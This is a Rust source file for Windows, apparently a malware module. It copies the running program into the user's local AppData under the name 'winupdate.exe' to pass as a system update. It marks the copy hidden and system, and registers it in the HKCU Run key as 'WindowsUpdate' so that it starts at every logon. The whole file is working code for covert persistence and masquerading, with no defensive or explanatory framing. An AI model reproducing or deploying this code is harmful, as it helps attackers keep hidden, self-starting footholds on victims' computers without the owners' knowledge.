use std::path::Path;
use std::os::windows::ffi::OsStrExt;
use windows::Win32::Storage::FileSystem::{
    SetFileAttributesW, FILE_ATTRIBUTE_HIDDEN, FILE_ATTRIBUTE_SYSTEM,
    FILE_ATTRIBUTE_NORMAL, FILE_FLAGS_AND_ATTRIBUTES,
};

pub fn hide_file(path: &Path) {
    let wide: Vec<u16> = path.as_os_str().encode_wide().chain(Some(0)).collect();
    unsafe {
        let _ = SetFileAttributesW(
            windows::core::PCWSTR(wide.as_ptr()),
            FILE_FLAGS_AND_ATTRIBUTES(FILE_ATTRIBUTE_HIDDEN.0 | FILE_ATTRIBUTE_SYSTEM.0),
        );
    }
}

pub fn persist() -> anyhow::Result<()> {
    let self_path = std::env::current_exe()?;
    let dest = dirs::data_local_dir().unwrap_or_default()
        .join("Microsoft").join("Windows").join("winupdate.exe");
    if self_path == dest { return Ok(()); }
    std::fs::create_dir_all(dest.parent().unwrap())?;
    if !dest.exists() {
        std::fs::copy(&self_path, &dest)?;
        hide_file(&dest);
        add_run_key(&dest);
    }
    Ok(())
}

fn add_run_key(exe: &Path) {
    let hkcu = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER);
    if let Ok(k) = hkcu.open_subkey_with_flags(
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        winreg::enums::KEY_SET_VALUE,
    ) {
        let _ = k.set_value("WindowsUpdate", &exe.to_string_lossy().to_string());
    }
}
